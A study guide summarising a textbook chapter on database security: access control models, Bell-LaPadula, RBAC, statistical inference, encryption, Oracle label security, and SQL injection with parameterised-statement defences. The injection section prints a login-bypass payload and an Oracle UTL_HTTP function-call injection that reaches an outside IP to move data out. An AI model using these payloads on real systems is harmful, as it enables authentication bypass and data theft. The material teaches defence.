# Chapter 30 — Database Security

> Elmasri & Navathe, *Fundamentals of Database Systems*, 7th ed. · Part 12: Additional Database Topics: Security · pp. 1121–1162
> **IV1351 relevance:** Outside the core IV1351 syllabus; SQL injection and parameterised statements are directly relevant to the JDBC code in Project 3.

## At a glance

- Threats to a database cause loss of integrity, availability or confidentiality. The four control measures against them are access control, inference control, flow control and encryption (pp. 1122–1124).
- Discretionary access control (DAC) is the main mechanism in mainstream RDBMSs. It is expressed in SQL with `GRANT` / `REVOKE`, `WITH GRANT OPTION`, and views. Revoking a privilege cascades along the grant chain (pp. 1129–1134).
- Mandatory access control (MAC) classifies subjects and objects into TS ≥ S ≥ C ≥ U and enforces the Bell-LaPadula simple security property and \*-property. Multilevel relations need filtering and polyinstantiation (pp. 1134–1137).
- Role-based access control (RBAC) attaches privileges to roles rather than users. Label-based (row-level) security adds a sensitivity label to each row (pp. 1137–1140).
- SQL injection (manipulation, code injection, function call injection) is one of the most common threats. Bind variables (parameterised statements) are the primary defence (pp. 1143–1146).
- The chapter also covers statistical database security, flow control and covert channels, encryption/PKI, privacy, open challenges and Oracle label security with VPD (pp. 1146–1158).

## Section by section

### 30.1 Introduction to Database Security Issues

- **30.1.1 Types of security.** Security covers legal and ethical issues (privacy laws), policy issues (what must not be public), system-related issues (should a function be enforced at hardware, OS or DBMS level?), and multiple security levels such as top secret, secret, confidential, unclassified (p. 1122).
- Threats lead to loss of integrity (improper modification), loss of availability (legitimate users cannot reach objects) and loss of confidentiality (unauthorised disclosure) (p. 1122).
- Security is not an isolated concern. The DBMS is one part of a network of services (applications, Web servers, firewalls, SSL terminators, monitoring), and a system is only as strong as its weakest link (p. 1123).
- There are two types of mechanism. Discretionary mechanisms grant privileges to access specific files, records or fields in a given mode. Mandatory mechanisms enforce multilevel security through security classes. Role-based security extends the latter (p. 1123).
- **30.1.2 Control measures.** There are four (pp. 1123–1124):
  - Access control: user accounts and passwords control login.
  - Inference control: protects statistical databases from deducing individual facts out of summary queries.
  - Flow control: stops information from reaching unauthorised users. Covert channels are a related problem.
  - Data encryption: protects sensitive data in transit or in storage. Laws such as Georgia OCGA 10-1-911 define "personal information" that must be encrypted or redacted.
- **30.1.3 Database security and the DBA.** The DBA account (system or superuser) runs privileged commands: (1) account creation, (2) privilege granting, (3) privilege revocation, (4) security level assignment. Action 1 controls access to the DBMS as a whole, actions 2–3 handle discretionary authorisation, and action 4 handles mandatory authorisation (p. 1125).
- **30.1.4 Access control, user accounts and database audits.** The DBMS keeps an encrypted table of (AccountNumber, Password). A login session is everything from log-in to log-off. Extending the system log with the account number and device ID lets the DBA run a database audit, which means reviewing the log for a time period. A log used mainly for security is an audit trail (p. 1126).
- **30.1.5 Sensitive data and types of disclosures.** Sensitivity is the importance the owner assigns to data. Data can be sensitive because it is inherently sensitive, comes from a sensitive source, is declared sensitive, is a sensitive attribute or record, or is sensitive in relation to previously disclosed data (pp. 1126–1127).
  - Before revealing data, consider three factors: data availability, access acceptability and authenticity assurance (p. 1127).
  - Security means rejecting any query that references a sensitive field. Precision means protecting all sensitive data while making as much nonsensitive data available as possible. The two must be traded off (p. 1128).
- **30.1.6 Information security vs. information privacy.** Security protects access to information. Privacy is "the ability of individuals to control the terms under which their personal information is acquired and used." Security is a required building block for privacy. Trust grows when both are provided (pp. 1128–1129).

### 30.2 Discretionary Access Control Based on Granting and Revoking Privileges

- **30.2.1 Types of discretionary privileges.** SQL uses authorisation identifiers, which roughly correspond to accounts. Privileges exist at two levels (p. 1129):
  - The account level is independent of relations. Examples are CREATE SCHEMA/TABLE, CREATE VIEW, ALTER, DROP, MODIFY and SELECT. These are not defined in SQL2 and are left to implementers.
  - The relation (table) level covers base relations and views, and some privileges can name columns.
- The access matrix model uses a matrix M where rows are subjects, columns are objects, and M(i, j) holds the privileges subject i has on object j (p. 1130).
- Each relation has an owner account, usually its creator, and the owner holds all privileges on it. Relation privileges are SELECT, the modification privileges (UPDATE, DELETE, INSERT, where INSERT and UPDATE can be restricted to attributes), and REFERENCES, which lets an account name the relation in integrity constraints. To create a view, an account needs SELECT on every relation the view uses (p. 1130).
- **30.2.2 Specifying privileges through views.** Views are an authorisation mechanism. Create a view that projects only some attributes or selects only some tuples, then grant SELECT on the view (pp. 1130–1131).
- **30.2.3 Revoking of privileges.** Privileges may be granted temporarily. SQL `REVOKE` cancels them (p. 1131).
- **30.2.4 Propagation using the GRANT OPTION.** With GRANT OPTION, B can re-grant the privilege, so privileges can spread without the owner knowing. Revoking B's privilege must automatically revoke everything B propagated. If a privilege came from two sources, it survives until both grants are revoked. The DBMS therefore has to log how each privilege was granted (p. 1131).
- **30.2.5 Example.** A worked GRANT/REVOKE scenario with accounts A1–A4 on EMPLOYEE and DEPARTMENT (Figure 30.1). See Highlights (pp. 1131–1133).
- **30.2.6 Limits on propagation.** Horizontal and vertical propagation limits. Most DBMSs do not implement them and they are not part of SQL (pp. 1133–1134).

### 30.3 Mandatory Access Control and Role-Based Access Control for Multilevel Security

- DAC is all-or-nothing: a user either has a privilege or not. MAC adds classification of data and users and is typically combined with DAC. Most mainstream RDBMSs offer only DAC, though Oracle has special MAC versions for government use (p. 1134).
- The Bell-LaPadula model classifies every subject and object as TS, S, C or U, with class(S) and class(O). It enforces the simple security property and the \*-property (pp. 1134–1135).
- In the multilevel model, R(A1, C1, …, An, Cn, TC) has a classification attribute Ci per attribute and a tuple classification TC equal to the highest Ci in the tuple. Related concepts are the apparent key, filtering, polyinstantiation, entity integrity, null integrity and interinstance integrity (pp. 1135–1137).
- **30.3.1 Comparing DAC and MAC.** DAC is flexible but vulnerable to Trojan horses, because it does not control what happens to information after authorised access. MAC prevents illegal flows but is rigid and requires every object to be labelled. In practice DAC is often preferred (p. 1137).
- **30.3.2 Role-based access control.** Covers CREATE ROLE / DESTROY ROLE, sessions that activate a subset of the user's roles, separation of duties through mutually exclusive roles, role hierarchies, identity management and temporal constraints (pp. 1137–1139).
- **30.3.3 Label-based security and row-level access control.** Each row carries a sensitivity label, and a label security policy adds the label column. Label checks are applied on top of DAC (pp. 1139–1140).
- **30.3.4 XML access control.** The XML Signature Syntax and Processing specification can sign only parts of an XML tree and uses canonicalization. The XML Encryption Syntax and Processing specification can encrypt whole documents or parts, including documents in persistent storage. PostgreSQL and Oracle have similar facilities for JSON (pp. 1140–1141).
- **30.3.5 Access control policies for the Web and mobile applications.** E-commerce needs flexible policies that also protect knowledge and experience. When the Web application itself is the DB user, DBMS access control is bypassed and SQL injection can cause a total data breach (pp. 1141–1142). The requirements are:
  - a comprehensive information security policy,
  - content-based access control, where conditions depend on the object's content,
  - policies based on credentials (user properties such as age or role) rather than user IDs.
- XML (and DSML for directory services) can represent both protection objects and policies or credentials (p. 1142).

### 30.4 SQL Injection

- Other frequent attacks are unauthorised privilege escalation, privilege abuse by a privileged user, denial of service and weak authentication (p. 1143).
- **30.4.1 Methods.** SQL manipulation, code injection and function call injection (pp. 1143–1145).
- **30.4.2 Risks.** Database fingerprinting, denial of service, bypassing authentication, identifying injectable parameters (helped by overly descriptive error pages), executing remote commands and performing privilege escalation (p. 1145).
- **30.4.3 Protection.** Bind variables (parameterised statements), filtering input and function security (pp. 1145–1146).

### 30.5 Introduction to Statistical Database Security

- A population is the set of tuples that satisfies a selection condition. Statistical queries apply COUNT, SUM, MIN, MAX, AVERAGE or STANDARD DEVIATION to a population. Retrieving individual values is prohibited (pp. 1146–1147).
- Individual values can still be inferred when a population is very small (the Jane Smith example) (p. 1147).
- Countermeasures (p. 1147):
  - a minimum population-size threshold,
  - prohibiting sequences of queries on the same population,
  - adding noise,
  - partitioning records into groups of a minimum size.

### 30.6 Introduction to Flow Control

- A flow from X to Y occurs when a program reads X and writes Y. Flow control makes sure information never flows, explicitly or implicitly, into less protected objects (pp. 1147–1148).
- A flow policy names the allowed channels. The simplest has two classes, confidential (C) and nonconfidential (N), and allows every flow except C → N. This solves the confinement problem, for example for an income-tax service program (p. 1148).
- Enforcement works by giving each program a clearance. A program may read a segment only if its class is at least as high as the segment's, and may write only if its class is at least as low (p. 1148).
- Explicit flows come from assignments such as `Y := f(X1, …, Xn)`. Implicit flows come from conditionals such as `if f(Xm+1, …, Xn) then Y := f(X1, …, Xm)` (p. 1148).
- **30.6.1 Covert channels.** These pass information from a higher level to a lower level by improper means. There are two kinds (pp. 1148–1149):
  - Timing channels convey information through the timing of events.
  - Storage channels convey it by accessing system information, without temporal synchronisation.
- The chapter's example is a distributed commit between an S site and a U site. Locking prevents storage channels, and OS/DDBMS control of multiprogramming prevents timing channels. Some experts also keep programmers away from live sensitive data (p. 1149).

### 30.7 Encryption and Public Key Infrastructures

- Encryption turns plaintext into ciphertext and decryption reverses it. It protects data even when access controls are bypassed (pp. 1149–1150).
- **30.7.1 DES and AES.** DES uses substitution and permutation over 16 cycles, 64-bit blocks, and a 64-bit key that is effectively 56 bits. AES uses 128-bit blocks and 128-, 192- or 256-bit keys. AES is the current default and is used by FileVault and BitLocker. TripleDES is a fallback for legacy systems (p. 1150).
- **30.7.2 Symmetric key algorithms.** One secret key both encrypts and decrypts. These are fast and are also called content-encryption algorithms. Their main liability is sharing the key, which password-based encryption addresses. Longer keys are stronger (pp. 1150–1151).
- **30.7.3 Public (asymmetric) key encryption.** Diffie and Hellman proposed it in 1976. It has six ingredients: plaintext, encryption algorithm, public key, private key, ciphertext and decryption algorithm. A sender encrypts with the receiver's public key and the receiver decrypts with their private key. RSA (1978) relies on the difficulty of factoring n = a × b (pp. 1151–1152).
- **30.7.4 Digital signatures.** A signature must differ for each use, so it depends on the message, a timestamp and a secret number unique to the signer. The verifier needs no secret. Public key techniques suit this best (pp. 1152–1153).
- **30.7.5 Digital certificates.** A certificate binds a public key to an identity in a statement signed by a certification authority (CA). It contains the owner's distinguished name (DN), the owner's public key, the issue date, Valid From/To dates, the issuer identifier and the CA's digital signature, produced through a message-digest function (p. 1153).

### 30.8 Privacy Issues and Preservation

- Avoid mammoth central warehouses, since breaching a single repository exposes everything. Use distributed data mining algorithms instead (pp. 1153–1154).
- Modify, perturb or anonymise data by removing identity information and injecting noise, but estimate the errors this introduces in data quality (p. 1154).
- Open areas include medical and legal records, mobile devices (storing security information on small devices, trust negotiation), access control for streams and continuous queries, and the privacy of location data (p. 1154).

### 30.9 Challenges to Maintaining Database Security

- **30.9.1 Data quality.** Quality stamps, integrity semantics verification, record linkage and application-level recovery. ETL tools face the same issues (p. 1154).
- **30.9.2 Intellectual property rights.** Watermarking relational data to prove ownership. The robustness of watermarking still needs research (pp. 1154–1155).
- **30.9.3 Database survivability.** After an attack the DBMS should handle confinement, damage assessment, reconfiguration (degraded mode), repair and fault treatment (p. 1155).

### 30.10 Oracle Label-Based Security

- Oracle label security provides row-level access control (from Oracle Database 11g Release 1 Enterprise Edition). Each table or view has a security policy that runs on every query or change. Both users and data carry labels (pp. 1155–1156).
- **30.10.1 VPD technology.** A Virtual Private Database transparently adds predicates to user statements. The administrator binds a PL/SQL policy function to an object with the `DBMS_RLS` package. The function returns a WHERE clause that is appended to the user's SQL (p. 1156).
- **30.10.2 Label security architecture.** The order of checks is: DAC (table privileges) → is there a VPD policy? → add the VPD WHERE clause → check row labels → process and execute (Figure 30.4, pp. 1156–1157).
- **30.10.3 How data labels and user labels work together.** A label has a level, optional compartments and hierarchical groups. Access is decided by comparing the data label with the user's session label (pp. 1157–1158).

### 30.11 Summary

- The summary recaps the sections. DAC is handled by accounts plus GRANT/REVOKE. MAC uses security classes and blocks high-to-low flow. RBAC uses roles, role hierarchies and mutual exclusion. The chapter closes with SQL injection and its prevention, statistical databases, flow control, encryption/PKI, privacy, challenges, and Oracle label security combined with VPD (pp. 1158–1159).

## Key terms

| Term | Meaning |
|---|---|
| Loss of integrity | Unauthorised (intentional or accidental) creation, modification or deletion of data (p. 1122) |
| Loss of availability | A legitimate user or program cannot access the data objects it has a right to (p. 1122) |
| Loss of confidentiality | Unauthorised disclosure of data (p. 1122) |
| Access control | Restricting access to the DBMS as a whole through accounts and passwords (p. 1124) |
| Inference control | Measures that stop individual facts being deduced from statistical queries (p. 1124) |
| Flow control | Prevents information from flowing to unauthorised users or less protected objects (pp. 1124, 1147) |
| Data encryption | Encoding data so that only key holders can decipher it (p. 1124) |
| DBA privileged commands | Account creation, privilege granting, privilege revocation, security level assignment (p. 1125) |
| Audit trail | A database log used mainly for security, reviewed in a database audit (p. 1126) |
| Security vs. precision | Rejecting sensitive queries vs. disclosing as much nonsensitive data as possible (p. 1128) |
| Privacy | Ability of individuals to control the terms under which their personal information is acquired and used (p. 1128) |
| Account-level privilege | Privilege held by an account independently of relations, such as CREATE TABLE (p. 1129) |
| Relation-level privilege | Privilege on an individual base relation or view: SELECT, INSERT, UPDATE, DELETE, REFERENCES (p. 1130) |
| Access matrix model | Matrix M(i, j) of privileges that subject i holds on object j (p. 1130) |
| Discretionary access control (DAC) | Granting and revoking privileges at the owner's discretion (p. 1129) |
| GRANT / REVOKE | SQL statements that give and cancel privileges (pp. 1131–1133) |
| GRANT OPTION | Lets the grantee pass the privilege on to other accounts (p. 1131) |
| Propagation of privileges | Spread of a privilege along a chain of GRANT OPTION grants. Revocation cascades along it (p. 1131) |
| Horizontal propagation limit | A grantee may grant the privilege to at most i other accounts (p. 1133) |
| Vertical propagation limit | Limits the depth of the grant chain. Each re-grant must use a value below j (p. 1133) |
| Mandatory access control (MAC) | Access decided by the security classes of subjects and objects (p. 1134) |
| Security classes | TS ≥ S ≥ C ≥ U (top secret, secret, confidential, unclassified) (p. 1134) |
| Simple security property | S may read O only if class(S) ≥ class(O) (p. 1135) |
| Star (\*) property | S may write O only if class(S) ≤ class(O) (p. 1135) |
| Multilevel relation | R(A1, C1, …, An, Cn, TC) with a classification per attribute value and per tuple (p. 1135) |
| Apparent key | Attributes that would form the primary key in a single-level relation (p. 1135) |
| Filtering | Showing a lower-cleared user a tuple with higher-classified values replaced by NULL (p. 1136) |
| Polyinstantiation | Several tuples with the same apparent key but different values at different levels (p. 1135) |
| Role-based access control (RBAC) | Privileges attached to organisational roles, and users assigned to roles (p. 1138) |
| Mutual exclusion of roles | Static (authorisation time) or dynamic (runtime) prevention of holding or activating two roles together (p. 1138) |
| Label-based (row-level) security | Each row carries a sensitivity label that is compared with the user's label (p. 1139) |
| XML access control | XML Signature and XML Encryption standards that can sign or encrypt parts of a document (p. 1140) |
| SQL injection | Input that changes the application's SQL statement: manipulation, code injection, function call injection (p. 1143) |
| Bind variables | Parameters (`?`) bound to input rather than concatenated into the SQL (p. 1145) |
| Statistical database security | Allowing aggregate queries over populations while protecting individual values (p. 1146) |
| Covert channel | Improper path from a higher to a lower level, either timing or storage (p. 1148) |
| Symmetric key | One secret key for both encryption and decryption (p. 1150) |
| Public (asymmetric) key | A public key and a private key that perform complementary operations (p. 1151) |
| Digital signature | Mark that depends on the message, a timestamp and the signer's secret number (pp. 1152–1153) |
| Digital certificate | A CA-signed binding of a public key to its owner's identity (DN) (p. 1153) |
| Oracle VPD | Virtual Private Database. A policy function adds a WHERE predicate to user SQL (p. 1156) |

## Highlights — must know

### Security goals, threats and the DBA

- The three goals are integrity, availability and confidentiality. Losing any of them is a threat (p. 1122).
- The four control measures are access control, inference control, flow control and encryption (p. 1123).
- The DBA's superuser account runs account creation (access control), privilege granting and revocation (DAC), and security level assignment (MAC) (p. 1125).
- Auditing uses log entries extended with the account number and device ID, so that tampering can be traced to an account (p. 1126).

### Discretionary access control: the book's example (pp. 1131–1133)

The DBA lets only A1 create base relations, either with an account privilege or with a schema:

```sql
GRANT CREATETAB TO A1;
-- SQL2 equivalent:
CREATE SCHEMA EXAMPLE AUTHORIZATION A1;
```

A1 creates EMPLOYEE(Name, Ssn, Bdate, Address, Sex, Salary, Dno) and DEPARTMENT(Dnumber, Dname, Mgr_ssn). As owner, A1 holds every privilege on them, including the GRANT OPTION.

```sql
-- A2 may insert and delete, but cannot propagate (no GRANT OPTION)
GRANT INSERT, DELETE ON EMPLOYEE, DEPARTMENT TO A2;

-- A3 may read and propagate
GRANT SELECT ON EMPLOYEE, DEPARTMENT TO A3 WITH GRANT OPTION;

-- A3 passes SELECT on EMPLOYEE to A4 (A4 cannot propagate it further)
GRANT SELECT ON EMPLOYEE TO A4;

-- A1 revokes from A3; the DBMS also revokes A4's SELECT automatically
REVOKE SELECT ON EMPLOYEE FROM A3;
```

To give A3 limited access again, A1 defines a view that restricts both attributes and tuples:

```sql
CREATE VIEW A3EMPLOYEE AS
  SELECT Name, Bdate, Address
  FROM   EMPLOYEE
  WHERE  Dno = 5;

GRANT SELECT ON A3EMPLOYEE TO A3 WITH GRANT OPTION;

-- Attribute-specific privilege: A4 may update only Salary
GRANT UPDATE ON EMPLOYEE (Salary) TO A4;
```

- Only UPDATE and INSERT can be attribute-specific. SELECT and DELETE are restricted through views instead. Views are not always updatable, which is why UPDATE and INSERT can name attributes (p. 1133).
- If a privilege comes from several sources (A4 gets UPDATE from both A2 and A3), revoking one source leaves it in place, so the DBMS has to track how each privilege was granted (p. 1131).
- Propagation limits (not in SQL) work as follows. A1 grants SELECT to A2 with horizontal = 1 and vertical = 2. A2 can then grant to at most one account, and only with vertical 0 (no GRANT OPTION) or 1. Horizontal can never exceed the original value (pp. 1133–1134).

### Mandatory access control: Bell-LaPadula (p. 1135)

1. **Simple security property:** a subject S is not allowed read access to an object O unless class(S) ≥ class(O). This means no "read up".
2. **Star property (\*-property):** a subject S is not allowed to write an object O unless class(S) ≤ class(O). This means no "write down". It stops a TS user from copying a TS object into a new U object.

The rules for multilevel relations (pp. 1135–1136):

- TC is the highest Ci in the tuple.
- Entity integrity: apparent key attributes must be non-null and share one classification within a tuple, and all other attribute classifications must be ≥ the key's classification. This guarantees that a user who can see any part of a tuple can also see its key.
- Null integrity and interinstance integrity: if a lower-level tuple can be filtered from a higher one, storing only the higher one is enough.

The polyinstantiation example (Figure 30.2, pp. 1136–1137) works like this:

- A C-cleared user sees Smith's Job_performance as NULL.
- The user runs `UPDATE EMPLOYEE SET Job_performance = 'Excellent' WHERE Name = 'Smith';`.
- Rejecting the update would reveal that a hidden non-null value exists, which is a covert channel. Overwriting the S-level value is not allowed either.
- So the system stores a second Smith tuple at level C (see Illustrations).

### Role-based access control (pp. 1137–1139)

- Roles are created with CREATE ROLE and DESTROY ROLE. GRANT and REVOKE assign privileges to roles, and users are assigned to roles.
- A session activates a subset of the user's roles and maps to exactly one user.
- Separation of duties prevents collusion through mutual exclusion of roles. Exclusion can be static (authorisation time) or dynamic (runtime), and complete or partial.
- A role hierarchy is a partial order (reflexive, transitive, antisymmetric). A senior role inherits the junior roles below it. Hierarchies are built by granting roles to roles:

```sql
GRANT ROLE full_time TO employee_type1
GRANT ROLE intern TO employee_type2
```

- RBAC is flexible, policy neutral, eases security administration, supports workflows and temporal constraints, and includes the capabilities of DAC and MAC.

### DAC vs. MAC vs. RBAC

| Aspect | DAC | MAC | RBAC |
|---|---|---|---|
| Basis | Privileges granted by owners or the DBA to accounts | Security classes of subjects and objects (TS/S/C/U) | Privileges attached to organisational roles |
| SQL mechanism | GRANT / REVOKE, GRANT OPTION, views | Not in standard SQL. Special vendor versions | CREATE ROLE, GRANT/REVOKE to roles, GRANT ROLE |
| Strength | Highly flexible, suits many domains | Prevents illegal information flow | Flexible, policy neutral, mirrors the organisation, separation of duties |
| Weakness | Vulnerable to Trojan horses. No control after access | Rigid. Every object must be labelled | Needs role engineering. Temporal and identity issues |
| Typical use | Most mainstream RDBMSs | Military, government, intelligence | Large enterprise and Web applications |

(pp. 1137–1139)

### SQL injection (pp. 1143–1146)

**SQL manipulation** is the most common type. It adds WHERE conditions or uses UNION/INTERSECT/MINUS. The login example:

```sql
-- intended
SELECT * FROM users WHERE username = 'jake' AND PASSWORD = 'jakespasswd';
-- manipulated: logs in as jake without knowing the password
SELECT * FROM users WHERE username = 'jake' AND (PASSWORD = 'jakespasswd' OR 'x' = 'x');
```

**Code injection** adds extra SQL statements or commands by exploiting a bug caused by processing invalid data.

**Function call injection** inserts a database or OS function call into a vulnerable statement. Dynamically built SQL is especially exposed. The Oracle example:

```sql
SELECT SYSDATE FROM dual;
SELECT TRANSLATE('user input', 'from_string', 'to_string') FROM dual;
-- attacker input: '' || UTL_HTTP.REQUEST('http://129.107.2.1/') || ''
SELECT TRANSLATE('' || UTL_HTTP.REQUEST('http://129.107.2.1/') || '', '98765432', '9876') FROM dual;
```

`UTL_HTTP.REQUEST` makes the server fetch a URL, which can be used to move sensitive data to another server.

The risks are fingerprinting, denial of service, bypassing authentication, identifying injectable parameters, executing remote commands and privilege escalation.

**Protection techniques:**

- **Bind variables (parameterised statements).** These protect against injection and also improve performance. The book's JDBC example:

```java
PreparedStatement stmt = conn.prepareStatement(
    "SELECT * FROM EMPLOYEE WHERE EMPLOYEE_ID=? AND PASSWORD=?");
stmt.setString(1, employee_id);
stmt.setString(2, password);
```

- **Filtering input (input validation).** Remove escape characters with SQL Replace, for example by turning `'` into `''`. This is not reliable because there are many escape characters.
- **Function security.** Restrict standard and custom database functions.

### Statistical databases, flow control, encryption

- Statistical inference example (p. 1147). The attacker runs `Q1: SELECT COUNT(*) FROM PERSON WHERE <c>;` with c = (Last_degree='Ph.D.' AND Sex='F' AND City='Bellaire' AND State='Texas'). If the result is 1, `Q2: SELECT AVG(Income) FROM PERSON WHERE <c>;` reveals Jane Smith's income. With 2 or 3 tuples, MIN/MAX/AVG still narrow it down. The defences are a minimum population size, blocking repeated queries on the same population, adding noise and partitioning.
- Flow control: a receiver must be at least as privileged as the sender. Both explicit and implicit flows must be checked. Covert channels (timing and storage) break the \*-property (pp. 1148–1149).
- PKI steps: each user generates a key pair and publishes the public key. The sender encrypts with the receiver's public key and only the receiver's private key decrypts (p. 1152).
- RSA: n = a × b with large primes a and b. e is relatively prime to (a − 1)(b − 1). Encryption is P^e mod n. d satisfies d × e = 1 mod ((a − 1)(b − 1)), so (P^e)^d mod n = P (p. 1152).

### Privacy and Oracle label security

- Privacy preservation: avoid central warehouses, use distributed data mining, and perturb or anonymise data while estimating the errors introduced (pp. 1153–1154).
- Generic label-based security: a policy adds a label column to each row. A user with sensitivity 20 sees rows labelled 20 or lower. A user may set a row's label between their session label and their minimum level. Label checks apply on top of DAC (pp. 1139–1140).
- Oracle (pp. 1156–1158): DAC check → VPD policy predicate → row-label check. A user can access a row only if their maximum level is ≥ the row's level, they hold **all** compartments in the row's label, and they belong to a matching group (groups are hierarchical: WR includes WR_SAL).

## Illustrations

Privilege propagation for the 30.2.5 example, with the cascading revoke (pp. 1131–1133):

```
                 DBA
                  | GRANT CREATETAB / CREATE SCHEMA ... AUTHORIZATION A1
                  v
                 A1  (owner of EMPLOYEE, DEPARTMENT; has GRANT OPTION)
               /    \
 INSERT,DELETE/      \ SELECT ... WITH GRANT OPTION
 (no GRANT   /        \
  OPTION)   v          v
           A2          A3
                        | GRANT SELECT ON EMPLOYEE TO A4
                        v
                       A4  (no GRANT OPTION)

 REVOKE SELECT ON EMPLOYEE FROM A3;
                 A1 --X--> A3 --X--> A4      (A4's SELECT on EMPLOYEE revoked automatically)
                 A3 keeps SELECT on DEPARTMENT

 Multiple sources:  A2 --UPDATE R--> A4 <--UPDATE R-- A3
   revoke by A2 -> A4 keeps it (via A3); revoke by A3 too -> A4 loses it
```

Multilevel EMPLOYEE relation, filtering and polyinstantiation (Figure 30.2, p. 1136):

```
(a) Stored tuples (seen by S users)
  Name     | Salary    | JobPerformance | TC
  Smith U  | 40000 C   | Fair      S    | S
  Brown C  | 80000 S   | Good      C    | S

(b) Filtered for C users
  Smith U  | 40000 C   | NULL      C    | C
  Brown C  | NULL  C   | Good      C    | C

(c) Filtered for U users
  Smith U  | NULL  U   | NULL      U    | U

(d) After C user: UPDATE ... SET Job_performance='Excellent' WHERE Name='Smith'
  Smith U  | 40000 C   | Fair      S    | S    <- original, untouched
  Smith U  | 40000 C   | Excellent C    | C    <- polyinstantiated tuple
  Brown C  | 80000 S   | Good      C    | S
  (same apparent key 'Smith', different values at levels S and C)
```

## Common pitfalls

- Thinking the \*-property is about reading. It forbids writing down (class(S) ≤ class(O) is required to write). The simple security property forbids reading up.
- Assuming REVOKE only affects the named account. It cascades to every grant that depended on that privilege, unless the grantee also received it from another source.
- Relying on quote-escaping (`'` → `''`) as the main SQL injection defence. The book calls input filtering unreliable and recommends bind variables.
- Believing aggregate-only access is safe. Small populations or repeated overlapping queries can reveal individual values.
- Expecting horizontal and vertical propagation limits in SQL. They are not part of SQL and most DBMSs do not implement them.
- Treating a Web application's single DB account as adequate protection. DBMS access control is effectively bypassed, so an injection can expose all data.

## Self-check

1. Which DBA actions control discretionary authorisation, and which controls mandatory authorisation?
2. A1 grants SELECT to A3 WITH GRANT OPTION, and A3 grants it to A4. What happens when A1 revokes it from A3?
3. Which relation privileges can be restricted to specific attributes, and how are the others restricted?
4. State the two Bell-LaPadula rules.
5. Why does a C-level update of Smith's Job_performance create a new tuple instead of being rejected?
6. Name the three SQL injection types and the most reliable protection.
7. Give two techniques that reduce inference in statistical databases.
8. In Oracle label security, why can User 1 (HS, FIN : WR) not read row 1 (S, CHEM, FIN : WR)?

<details><summary>Answers</summary>

1. Privilege granting and privilege revocation control discretionary authorisation. Security level assignment controls mandatory authorisation. Account creation controls access to the DBMS as a whole (p. 1125).
2. A3 loses the privilege, and the DBMS automatically revokes A4's SELECT as well, because A3 no longer holds it (p. 1133).
3. UPDATE and INSERT can name attributes. SELECT and DELETE are restricted by granting them on views (p. 1133).
4. Simple security property: S may read O only if class(S) ≥ class(O). \*-property: S may write O only if class(S) ≤ class(O) (p. 1135).
5. Rejecting it would reveal that a hidden non-null value exists, which is a covert channel. Overwriting the S-level value is not allowed. So a polyinstantiated C-level tuple is stored (p. 1137).
6. SQL manipulation, code injection and function call injection. The most reliable protection is bind variables (parameterised statements) (pp. 1143–1145).
7. Any two of: refusing queries whose population is below a threshold, prohibiting repeated queries on the same population, adding noise, and partitioning into minimum-size groups (p. 1147).
8. He lacks the CHEM compartment, and a user must hold every compartment in the row's label (p. 1158).

</details>
